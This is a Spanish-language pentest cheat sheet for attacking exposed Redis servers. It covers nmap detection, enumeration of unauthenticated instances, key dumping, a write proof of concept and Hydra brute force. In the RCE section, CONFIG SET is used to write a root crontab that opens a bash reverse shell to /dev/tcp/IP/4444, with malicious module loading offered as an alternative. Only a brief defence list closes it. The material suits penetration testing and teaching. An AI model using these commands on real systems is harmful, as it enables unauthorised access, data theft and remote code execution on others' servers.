# Redis — ataque y reconocimiento

## Detección
```bash
nmap -p- -sV <ip> | grep -i redis
redis-cli -h <ip> -p <puerto> PING        # +PONG = sin auth
```

## Sin autenticación (crítico)
```bash
redis-cli -h <ip> INFO server        # versión, uptime, config
redis-cli -h <ip> CONFIG GET dir     # ¿CONFIG habilitado?
redis-cli -h <ip> DBSIZE
redis-cli -h <ip> --scan --count 20  # listar claves
redis-cli -h <ip> GET <clave>
redis-cli -h <ip> CLIENT LIST        # clientes internos = topología
```

## Escritura / prueba de PoC
```bash
redis-cli -h <ip> SET pentest:proof "prueba"   # OK = escritura
redis-cli -h <ip> GET pentest:proof
redis-cli -h <ip> DEL pentest:proof            # limpiar siempre
```

## Escalada a RCE (contenedor/host)
```bash
redis-cli -h <ip> CONFIG SET dir /var/spool/cron/crontabs
redis-cli -h <ip> CONFIG SET dbfilename root
redis-cli -h <ip> SET x "\n\n* * * * * root bash -c 'bash -i >& /dev/tcp/IP/4444 0>&1'\n\n"
redis-cli -h <ip> SAVE
# o módulo: CONFIG SET dir /tmp && MODULE LOAD /tmp/evil.so
```

## Con contraseña (NOAUTH)
```bash
redis-cli -h <ip> -a 'password' --no-auth-warning
# fuerza bruta: hydra -L users.txt -P pass.txt <ip> -s <puerto> redis
```

## Defensa
- `requirepass` / ACLs por usuario, `protected-mode yes`, bind a red interna.
- Bloquear puertos (6379/6380…) en el cortafuegos hacia Internet.
